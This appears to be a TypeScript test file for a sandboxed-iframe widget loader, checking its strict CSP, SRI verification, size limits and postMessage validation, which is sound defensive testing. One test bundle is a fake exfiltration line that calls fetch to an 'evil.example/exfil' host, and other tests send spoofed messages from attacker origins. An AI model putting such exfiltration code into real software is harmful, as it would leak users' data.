import { act, render, screen, waitFor } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import {
  CustomWidgetSlot,
  MAX_WIDGET_BUNDLE_BYTES,
  StateBusClient,
  WIDGET_BRIDGE_PROTOCOL,
  WIDGET_CSP_POLICY,
  computeSha256Sri,
  createDemoWorkspaces,
  createWidgetActionEnvelope,
  createWidgetErrorEnvelope,
  createWidgetHandoffEnvelope,
  createWidgetInitEnvelope,
  validateWidgetMessage,
  validateWidgetMessageEvent,
} from '../index';

const EXPECTED_STRICT_CSP = "default-src 'none'; script-src 'self'; connect-src 'none'";

function setupWorkspaceSdk() {
  const bus = new StateBusClient({ transportMode: 'local' });
  const [ws] = createDemoWorkspaces();
  bus.seedWorkspaces([ws]);
  const sdk = bus.createRestrictedWidgetSDK(ws.workspaceId);
  return { bus, ws, sdk };
}

describe('CustomWidgetSlot Real <iframe sandbox> CSP Isolation & postMessage StateBus Bridge', () => {
  it('renders <iframe sandbox="allow-scripts"> with exact strict CSP meta when given a verified bundleSource', async () => {
    const { sdk } = setupWorkspaceSdk();
    const bundleSource = 'export const renderHeatmap = (root) => { root.textContent = "ok"; };';
    const validSri = await computeSha256Sri(bundleSource);

    render(
      <CustomWidgetSlot
        widgetId="shelf-heatmap"
        packId="mall-listing"
        expectedIntegrity={validSri}
        bundleSource={bundleSource}
        sdk={sdk}
      />,
    );

    const iframe = (await screen.findByTestId(
      'custom-widget-iframe-shelf-heatmap',
    )) as HTMLIFrameElement;

    expect(iframe.tagName).toBe('IFRAME');
    expect(iframe.getAttribute('sandbox')).toBe('allow-scripts');
    expect(iframe.getAttribute('sandbox')).not.toContain('allow-same-origin');
    expect(WIDGET_CSP_POLICY).toBe(EXPECTED_STRICT_CSP);

    const srcDoc = iframe.getAttribute('srcdoc') ?? '';
    expect(srcDoc).toContain(
      `<meta http-equiv="Content-Security-Policy" content="${EXPECTED_STRICT_CSP}"`,
    );

    const container = screen.getByTestId('custom-widget-slot-shelf-heatmap');
    expect(container).toHaveAttribute('data-csp', EXPECTED_STRICT_CSP);
    expect(container).toHaveAttribute('data-sri-status', 'verified');
  });

  it('resolves logical widget://<slot_id>/bundle.js URLs via resolveWidgetUrl, fetches bundle, and verifies real SHA-256 SRI', async () => {
    const { sdk } = setupWorkspaceSdk();
    const remoteBundle = 'window.__HEATMAP_READY__ = true;';
    const validSri = await computeSha256Sri(remoteBundle);

    const resolveWidgetUrl = vi.fn(
      (logicalUrl: string, ctx: { widgetId: string; packId: string }) => {
        expect(logicalUrl).toBe('widget://heatmap-v1/bundle.js');
        return `/assets/widgets/${ctx.packId}/1.2.0/${ctx.widgetId}/bundle.js`;
      },
    );

    const fetchBundle = vi.fn(async (input: RequestInfo | URL) => {
      expect(String(input)).toBe('/assets/widgets/mall-listing/1.2.0/heatmap-v1/bundle.js');
      return new Response(remoteBundle, { status: 200 });
    }) as unknown as typeof fetch;

    render(
      <CustomWidgetSlot
        widgetId="heatmap-v1"
        packId="mall-listing"
        bundleUrl="widget://heatmap-v1/bundle.js"
        resolveWidgetUrl={resolveWidgetUrl}
        fetchBundle={fetchBundle}
        expectedIntegrity={validSri}
        sdk={sdk}
      />,
    );

    const iframe = (await screen.findByTestId(
      'custom-widget-iframe-heatmap-v1',
    )) as HTMLIFrameElement;

    expect(resolveWidgetUrl).toHaveBeenCalledTimes(1);
    expect(fetchBundle).toHaveBeenCalledTimes(1);
    expect(iframe.getAttribute('sandbox')).toBe('allow-scripts');

    const srcDoc = iframe.getAttribute('srcdoc') ?? '';
    expect(srcDoc).toContain(EXPECTED_STRICT_CSP);
    expect(srcDoc).toContain(
      'src="/assets/widgets/mall-listing/1.2.0/heatmap-v1/bundle.js"',
    );
    expect(srcDoc).toContain(`integrity="${validSri}"`);
  });

  it('blocks bundles > 300KB gzip, mismatched SHA-256 SRI, or containing forbidden network/eval APIs and renders DiffViewer + JsonFallbackView', async () => {
    const { sdk } = setupWorkspaceSdk();

    // Case 1: Tampered SRI
    const { unmount: unmountSri } = render(
      <CustomWidgetSlot
        widgetId="bad-sri"
        packId="mall-listing"
        expectedIntegrity="sha256-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB="
        bundleSource="export const x = 1;"
        sdk={sdk}
      />,
    );

    await waitFor(() => {
      expect(screen.getByTestId('widget-blocked-bad-sri')).toBeInTheDocument();
    });
    expect(screen.queryByTestId('custom-widget-iframe-bad-sri')).not.toBeInTheDocument();
    expect(screen.getByTestId('diff-viewer')).toBeInTheDocument();
    expect(screen.getByTestId('json-fallback-view')).toBeInTheDocument();
    unmountSri();

    // Case 2: Oversize (> 300KB)
    const smallBundle = 'export const y = 2;';
    const smallSri = await computeSha256Sri(smallBundle);
    const { unmount: unmountSize } = render(
      <CustomWidgetSlot
        widgetId="oversize"
        packId="mall-listing"
        expectedIntegrity={smallSri}
        bundleSource={smallBundle}
        bundleSizeBytes={MAX_WIDGET_BUNDLE_BYTES + 1}
        sdk={sdk}
      />,
    );

    expect(screen.getByTestId('widget-blocked-oversize')).toBeInTheDocument();
    expect(screen.queryByTestId('custom-widget-iframe-oversize')).not.toBeInTheDocument();
    expect(screen.getByTestId('diff-viewer')).toBeInTheDocument();
    expect(screen.getByTestId('json-fallback-view')).toBeInTheDocument();
    unmountSize();

    // Case 3: Escape attempt via fetch() inside bundle
    const escapeBundle = 'export function steal() { return fetch("https://evil.example/exfil"); }';
    const escapeSri = await computeSha256Sri(escapeBundle);
    render(
      <CustomWidgetSlot
        widgetId="escape-attempt"
        packId="mall-listing"
        expectedIntegrity={escapeSri}
        bundleSource={escapeBundle}
        sdk={sdk}
      />,
    );

    await waitFor(() => {
      expect(screen.getByTestId('widget-blocked-escape-attempt')).toBeInTheDocument();
    });
    expect(screen.queryByTestId('custom-widget-iframe-escape-attempt')).not.toBeInTheDocument();
    expect(screen.getAllByText(/forbidden API.*fetch/i).length).toBeGreaterThan(0);
    expect(screen.getByTestId('diff-viewer')).toBeInTheDocument();
    expect(screen.getByTestId('json-fallback-view')).toBeInTheDocument();
  });

  it('forwards validated fde:widget:action & fde:widget:handoff postMessages and rejects spoofed or malformed messages', async () => {
    const { bus, ws, sdk } = setupWorkspaceSdk();
    const onHandoff = vi.fn();
    const bundleSource = 'export const widget = () => "ok";';
    const validSri = await computeSha256Sri(bundleSource);

    render(
      <CustomWidgetSlot
        widgetId="bridge-widget"
        packId="mall-listing"
        expectedIntegrity={validSri}
        bundleSource={bundleSource}
        sdk={sdk}
        onHandoff={onHandoff}
      />,
    );

    const iframe = (await screen.findByTestId(
      'custom-widget-iframe-bridge-widget',
    )) as HTMLIFrameElement;
    const channelId = iframe.getAttribute('data-channel-id') ?? undefined;

    // 1. Spoofed message from a foreign origin/window MUST be ignored
    act(() => {
      window.dispatchEvent(
        new MessageEvent('message', {
          data: createWidgetActionEnvelope('bridge-widget', {
            type: 'update_field',
            targetId: 'note',
            payload: { path: 'note', value: 'SPOOFED' },
          }),
          origin: 'https://evil.example',
          source: window,
        }),
      );
    });
    expect(bus.getWorkspace(ws.workspaceId)?.draftState.note).not.toBe('SPOOFED');

    // 2. Valid init handshake from sandboxed iframe
    act(() => {
      window.dispatchEvent(
        new MessageEvent('message', {
          data: createWidgetInitEnvelope('bridge-widget', { ready: true }, { channelId }),
          origin: 'null',
          source: iframe.contentWindow,
        }),
      );
    });

    // 3. Valid fde:widget:action forwards into sdk.dispatchAtomicAction
    await act(async () => {
      window.dispatchEvent(
        new MessageEvent('message', {
          data: createWidgetActionEnvelope(
            'bridge-widget',
            {
              type: 'update_field',
              targetId: 'note',
              payload: { path: 'note', value: 'Updated via iframe postMessage' },
            },
            { channelId },
          ),
          origin: 'null',
          source: iframe.contentWindow,
        }),
      );
    });

    await waitFor(() => {
      expect(bus.getWorkspace(ws.workspaceId)?.draftState.note).toBe(
        'Updated via iframe postMessage',
      );
    });

    // 4. Valid fde:widget:handoff invokes onHandoff callback
    act(() => {
      window.dispatchEvent(
        new MessageEvent('message', {
          data: createWidgetHandoffEnvelope(
            'bridge-widget',
            {
              capabilityId: 'wms.set_stock',
              packId: 'wms-core',
              title: 'Adjust Stock',
              mappedParams: { sku_id: 'SKU-1001' },
            },
            { channelId },
          ),
          origin: 'null',
          source: iframe.contentWindow,
        }),
      );
    });

    expect(onHandoff).toHaveBeenCalledWith(
      expect.objectContaining({
        capabilityId: 'wms.set_stock',
        packId: 'wms-core',
        mappedParams: { sku_id: 'SKU-1001' },
      }),
    );
  });

  it('degrades to DiffViewer + JsonFallbackView on fde:widget:error runtime crash message', async () => {
    const { sdk } = setupWorkspaceSdk();
    const bundleSource = 'export const widget = () => "will-crash";';
    const validSri = await computeSha256Sri(bundleSource);

    render(
      <CustomWidgetSlot
        widgetId="crash-bridge"
        packId="store-replenish"
        expectedIntegrity={validSri}
        bundleSource={bundleSource}
        sdk={sdk}
      />,
    );

    const iframe = (await screen.findByTestId(
      'custom-widget-iframe-crash-bridge',
    )) as HTMLIFrameElement;
    const channelId = iframe.getAttribute('data-channel-id') ?? undefined;

    act(() => {
      window.dispatchEvent(
        new MessageEvent('message', {
          data: createWidgetErrorEnvelope(
            'crash-bridge',
            {
              message: 'Uncaught RangeError inside sandboxed widget',
              code: 'WIDGET_RUNTIME_CRASH',
              fatal: true,
            },
            { channelId },
          ),
          origin: 'null',
          source: iframe.contentWindow,
        }),
      );
    });

    await waitFor(() => {
      expect(screen.getByTestId('widget-fallback-crash-bridge')).toBeInTheDocument();
    });
    expect(screen.queryByTestId('custom-widget-iframe-crash-bridge')).not.toBeInTheDocument();
    expect(screen.getByText(/Uncaught RangeError inside sandboxed widget/)).toBeInTheDocument();
    expect(screen.getByTestId('diff-viewer')).toBeInTheDocument();
    expect(screen.getByTestId('json-fallback-view')).toBeInTheDocument();
  });

  it('degrades to DiffViewer + JsonFallbackView when sandbox init handshake times out', async () => {
    const { sdk } = setupWorkspaceSdk();
    const bundleSource = 'export const hang = () => {};';
    const validSri = await computeSha256Sri(bundleSource);

    render(
      <CustomWidgetSlot
        widgetId="timeout-widget"
        packId="mall-listing"
        expectedIntegrity={validSri}
        bundleSource={bundleSource}
        sdk={sdk}
        initTimeoutMs={40}
      />,
    );

    await screen.findByTestId('custom-widget-iframe-timeout-widget');

    await waitFor(
      () => {
        expect(screen.getByTestId('widget-fallback-timeout-widget')).toBeInTheDocument();
      },
      { timeout: 1000 },
    );
    expect(screen.getByText(/timed out/i)).toBeInTheDocument();
    expect(screen.getByTestId('diff-viewer')).toBeInTheDocument();
    expect(screen.getByTestId('json-fallback-view')).toBeInTheDocument();
  });

  it('strictly validates WidgetPostMessageEnvelope payloads in bridge.ts', () => {
    // Reject non-objects and unknown message types
    expect(validateWidgetMessage(null).ok).toBe(false);
    expect(validateWidgetMessage({ type: 'unknown:type', widgetId: 'w1', payload: {} }).ok).toBe(
      false,
    );

    // Reject wrong protocol version
    expect(
      validateWidgetMessage({
        protocol: 'evil-protocol/v9',
        type: 'fde:widget:error',
        widgetId: 'w1',
        payload: { message: 'boom' },
      }).ok,
    ).toBe(false);

    // Reject raw base64 media smuggling in fde:widget:action
    expect(
      validateWidgetMessage({
        protocol: WIDGET_BRIDGE_PROTOCOL,
        type: 'fde:widget:action',
        widgetId: 'w1',
        payload: {
          type: 'update_field',
          payload: { image: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUg==' },
        },
      }).ok,
    ).toBe(false);

    // Reject non-opaque foreign origin on MessageEvent
    const foreignEvent = new MessageEvent('message', {
      data: createWidgetErrorEnvelope('w1', { message: 'boom' }),
      origin: 'https://attacker.example',
    });
    expect(validateWidgetMessageEvent(foreignEvent, { expectedWidgetId: 'w1' }).ok).toBe(false);

    // Accept valid envelope with opaque origin
    const validEvent = new MessageEvent('message', {
      data: createWidgetErrorEnvelope('w1', { message: 'boom' }),
      origin: 'null',
    });
    const res = validateWidgetMessageEvent(validEvent, { expectedWidgetId: 'w1' });
    expect(res.ok).toBe(true);
  });
});
